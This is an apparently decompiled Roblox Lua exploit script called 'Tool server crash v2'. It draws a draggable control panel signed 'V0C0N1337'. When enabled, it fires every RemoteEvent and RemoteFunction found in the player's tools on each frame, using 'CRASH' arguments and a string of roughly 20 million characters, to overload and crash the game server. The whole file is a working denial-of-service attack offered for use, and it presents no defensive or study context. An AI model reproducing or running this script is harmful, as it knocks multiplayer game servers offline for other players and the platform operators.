
local _LocalPlayer = game.Players.LocalPlayer
local _TweenService = game:GetService('TweenService')
local u3 = false
local u4 = nil
local u5 = 'LooksmaxxMobilePayloadGUI'

local function u63()
    local v6 = _LocalPlayer.PlayerGui:FindFirstChild(u5)

    if v6 then
        v6:Destroy()
    end

    local _ScreenGui = Instance.new('ScreenGui')

    _ScreenGui.Name = u5
    _ScreenGui.IgnoreGuiInset = true
    _ScreenGui.ResetOnSpawn = false
    _ScreenGui.Parent = _LocalPlayer:WaitForChild('PlayerGui')

    local _Frame = Instance.new('Frame', _ScreenGui)

    _Frame.Size = UDim2.new(0, 210, 0, 174)
    _Frame.Position = UDim2.new(0.5, -105, 0.7, -87)
    _Frame.BackgroundColor3 = Color3.fromRGB(18, 22, 28)
    _Frame.BackgroundTransparency = 0.07
    _Frame.BorderSizePixel = 0
    _Frame.Active = true

    local _UIStroke = Instance.new('UIStroke', _Frame)

    _UIStroke.Thickness = 2
    _UIStroke.Color = Color3.fromRGB(10, 255, 90)
    _UIStroke.Transparency = 0.2
    _UIStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
    Instance.new('UICorner', _Frame).CornerRadius = UDim.new(0, 14)

    local _ImageLabel = Instance.new('ImageLabel', _Frame)

    _ImageLabel.Size = UDim2.new(1, 18, 1, 18)
    _ImageLabel.Position = UDim2.new(0, -9, 0, -9)
    _ImageLabel.BackgroundTransparency = 1
    _ImageLabel.Image = 'rbxassetid://5028857084'
    _ImageLabel.ImageColor3 = _UIStroke.Color
    _ImageLabel.ImageTransparency = 0.88
    _ImageLabel.ZIndex = 0

    local _ImageLabel2 = Instance.new('ImageLabel', _Frame)

    _ImageLabel2.Size = UDim2.new(0, 46, 0, 46)
    _ImageLabel2.Position = UDim2.new(0.5, -23, 0, 7)
    _ImageLabel2.BackgroundTransparency = 1
    _ImageLabel2.Image = 'rbxthumb://type=Asset&id=99904850377589&w=150&h=150'
    _ImageLabel2.ScaleType = Enum.ScaleType.Fit
    _ImageLabel2.ZIndex = 3

    local _TextLabel = Instance.new('TextLabel', _Frame)

    _TextLabel.Size = UDim2.new(1, -18, 0, 20)
    _TextLabel.Position = UDim2.new(0, 9, 0, 58)
    _TextLabel.BackgroundTransparency = 1
    _TextLabel.Text = 'Tool server crash v2'
    _TextLabel.Font = Enum.Font.GothamBlack
    _TextLabel.TextSize = 15
    _TextLabel.TextColor3 = Color3.fromRGB(10, 255, 90)
    _TextLabel.TextStrokeTransparency = 0.7
    _TextLabel.ZIndex = 3

    local _TextLabel2 = Instance.new('TextLabel', _Frame)

    _TextLabel2.Size = UDim2.new(1, -18, 0, 16)
    _TextLabel2.Position = UDim2.new(0, 9, 0, 78)
    _TextLabel2.BackgroundTransparency = 1
    _TextLabel2.Font = Enum.Font.GothamSemibold
    _TextLabel2.TextSize = 12
    _TextLabel2.TextColor3 = Color3.fromRGB(200, 255, 200)
    _TextLabel2.Text = 'Duration: hello skids :P'
    _TextLabel2.TextStrokeTransparency = 0.92
    _TextLabel2.ZIndex = 3

    local _TextLabel3 = Instance.new('TextLabel', _Frame)

    _TextLabel3.Size = UDim2.new(1, -18, 0, 16)
    _TextLabel3.Position = UDim2.new(0, 9, 0, 98)
    _TextLabel3.BackgroundTransparency = 1
    _TextLabel3.Font = Enum.Font.GothamSemibold
    _TextLabel3.TextSize = 12
    _TextLabel3.TextColor3 = Color3.fromRGB(165, 255, 190)
    _TextLabel3.Text = u3 and 'Status: ENABLED' or 'Status: Disabled'
    _TextLabel3.TextStrokeTransparency = 0.92
    _TextLabel3.ZIndex = 3

    local _TextButton = Instance.new('TextButton', _Frame)

    _TextButton.Size = UDim2.new(0.42, 0, 0, 34)
    _TextButton.Position = UDim2.new(0.06, 0, 0, 124)
    _TextButton.Text = 'Enable'
    _TextButton.Font = Enum.Font.GothamBold
    _TextButton.TextSize = 15
    _TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
    _TextButton.BackgroundColor3 = Color3.fromRGB(25, 200, 110)
    _TextButton.BorderSizePixel = 0
    Instance.new('UICorner', _TextButton).CornerRadius = UDim.new(0, 10)
    _TextButton.ZIndex = 3

    local _TextButton2 = Instance.new('TextButton', _Frame)

    _TextButton2.Size = UDim2.new(0.42, 0, 0, 34)
    _TextButton2.Position = UDim2.new(0.52, 0, 0, 124)
    _TextButton2.Text = 'Disable'
    _TextButton2.Font = Enum.Font.GothamBold
    _TextButton2.TextSize = 15
    _TextButton2.TextColor3 = Color3.fromRGB(255, 255, 255)
    _TextButton2.BackgroundColor3 = Color3.fromRGB(230, 60, 65)
    _TextButton2.BorderSizePixel = 0
    Instance.new('UICorner', _TextButton2).CornerRadius = UDim.new(0, 10)
    _TextButton2.ZIndex = 3

    local _TextLabel4 = Instance.new('TextLabel', _ScreenGui)

    _TextLabel4.Size = UDim2.new(0, 120, 0, 20)
    _TextLabel4.Position = UDim2.new(1, -130, 1, -36)
    _TextLabel4.BackgroundTransparency = 0.3
    _TextLabel4.BackgroundColor3 = Color3.fromRGB(18, 22, 28)
    _TextLabel4.TextColor3 = Color3.fromRGB(10, 255, 90)
    _TextLabel4.Font = Enum.Font.GothamBlack
    _TextLabel4.TextSize = 13
    _TextLabel4.TextStrokeTransparency = 0.3
    _TextLabel4.TextXAlignment = Enum.TextXAlignment.Right
    _TextLabel4.Text = 'V0C0N1337'
    Instance.new('UICorner', _TextLabel4).CornerRadius = UDim.new(0, 8)
    _TextLabel4.ZIndex = 4

    local u18 = nil
    local u19 = nil
    local u20 = nil

    _Frame.InputBegan:Connect(function(p21)
        if p21.UserInputType == Enum.UserInputType.MouseButton1 or p21.UserInputType == Enum.UserInputType.Touch then
            u18 = true
            u19 = p21.Position
            u20 = _Frame.Position

            p21.Changed:Connect(function()
                if p21.UserInputState == Enum.UserInputState.End then
                    u18 = false
                end
            end)
        end
    end)
    _Frame.InputChanged:Connect(function(p22)
        if u18 and (p22.UserInputType == Enum.UserInputType.MouseMovement or p22.UserInputType == Enum.UserInputType.Touch) then
            local v23 = p22.Position - u19

            _Frame.Position = UDim2.new(u20.X.Scale, u20.X.Offset + v23.X, u20.Y.Scale, u20.Y.Offset + v23.Y)
        end
    end)

    _Frame.Visible = true
    _Frame.Position = UDim2.new(0.5, -105, 1, 200)

    _TweenService:Create(_Frame, TweenInfo.new(0.7, Enum.EasingStyle.Sine, Enum.EasingDirection.Out), {
        Position = UDim2.new(0.5, -105, 0.7, -87),
    }):Play()

    local function v32(p24, p25)
        spawn(function()
            while p24.Parent do
                local v26 = _TweenService
                local _Create = v26.Create
                local v28 = p24
                local v29 = TweenInfo.new(0.65, Enum.EasingStyle.Sine)
                local v30 = {
                    BackgroundColor3 = p25:lerp(Color3.fromRGB(255, 255, 255), 0.12),
                }

                _Create(v26, v28, v29, v30):Play()
                wait(0.65)

                local v31 = {BackgroundColor3 = p25}

                _TweenService:Create(p24, TweenInfo.new(0.65, Enum.EasingStyle.Sine), v31):Play()
                wait(0.65)
            end
        end)
    end

    v32(_TextButton, Color3.fromRGB(25, 200, 110))
    v32(_TextButton2, Color3.fromRGB(230, 60, 65))
    spawn(function()
        local v33 = 0

        while _TextLabel4.Parent do
            v33 = v33 + 0.05

            local v34 = math.floor(10 + math.abs(math.sin(v33)) * 45)
            local v35 = math.floor(220 + math.abs(math.sin(v33 + 2)) * 30)
            local v36 = math.floor(90 + math.abs(math.sin(v33 + 4)) * 80)

            _TextLabel4.TextColor3 = Color3.fromRGB(v34, v35, v36)
            _TextLabel4.Text = 'V0C0N1337'

            wait(0.06)
        end
    end)

    local function u38()
        local v37 = 'V0C0NHERZAMANHERYERDE'

        for _ = 1, 20 do
            v37 = v37 .. v37
        end

        return v37
    end
    local function u48()
        local v39, v40, v41 = pairs({
            _LocalPlayer.Backpack,
            _LocalPlayer.Character,
        })
        local v42 = {}

        while true do
            local v43

            v41, v43 = v39(v40, v41)

            if v41 == nil then
                break
            end

            local v44, v45, v46 = pairs(v43:GetChildren())

            while true do
                local v47

                v46, v47 = v44(v45, v46)

                if v46 == nil then
                    break
                end
                if v47:IsA('Tool') then
                    table.insert(v42, v47)
                end
            end
        end

        return v42
    end
    local function u55(p49, p50)
        local v51, v52, v53 = pairs(p49:GetDescendants())

        while true do
            local u54

            v53, u54 = v51(v52, v53)

            if v53 == nil then
                break
            end
            if u54:IsA('RemoteEvent') then
                for _ = 1, 8 do
                    pcall(function()
                        u54:FireServer(p50)
                        u54:FireServer('CRASH', p50)
                        u54:FireServer({
                            p50,
                            math.huge,
                            true,
                        })
                        u54:FireServer('PlaySong', p50)
                    end)
                end
            elseif u54:IsA('RemoteFunction') then
                for _ = 1, 4 do
                    pcall(function()
                        u54:InvokeServer(p50)
                        u54:InvokeServer('CRASH', p50)
                        u54:InvokeServer({
                            p50,
                            math.random(1, 999999),
                        })
                    end)
                end
            end
        end

        pcall(function()
            if p49.Activate then
                p49:Activate()
            end
        end)
        pcall(function()
            if p49.ActivateClient then
                p49:ActivateClient()
            end
        end)
    end
    local function u61()
        if not u3 then
            u3 = true
            _TextLabel3.Text = 'Status: ENABLED'

            _TweenService:Create(_TextLabel3, TweenInfo.new(0.25), {
                TextColor3 = Color3.fromRGB(10, 255, 90),
            }):Play()

            local u56 = u38()

            u4 = game:GetService('RunService').RenderStepped:Connect(function()
                if u3 then
                    local v57, v58, v59 = pairs(u48())

                    while true do
                        local v60

                        v59, v60 = v57(v58, v59)

                        if v59 == nil then
                            break
                        end
                        if v60.Parent ~= _LocalPlayer.Character then
                            v60.Parent = _LocalPlayer.Character
                        end

                        u55(v60, u56)
                    end
                end
            end)
        end
    end
    local function u62()
        u3 = false
        _TextLabel3.Text = 'Status: Disabled'

        _TweenService:Create(_TextLabel3, TweenInfo.new(0.25), {
            TextColor3 = Color3.fromRGB(165, 255, 190),
        }):Play()

        if u4 then
            u4:Disconnect()

            u4 = nil
        end
    end

    _TextButton.MouseButton1Click:Connect(function()
        if not u3 then
            u61()
        end
    end)
    _TextButton2.MouseButton1Click:Connect(function()
        if u3 then
            u62()
        end
    end)

    return _ScreenGui
end
local function v65()
    while true do
        local u64 = _LocalPlayer.PlayerGui:FindFirstChild(u5) or u63()

        u64.AncestryChanged:Connect(function()
            if not u64:IsDescendantOf(game) then
                wait(0.1)
                u63()
            end
        end)
        wait(1)
    end
end

spawn(v65)
_LocalPlayer.CharacterAdded:Connect(function()
    wait(0.1)
end)
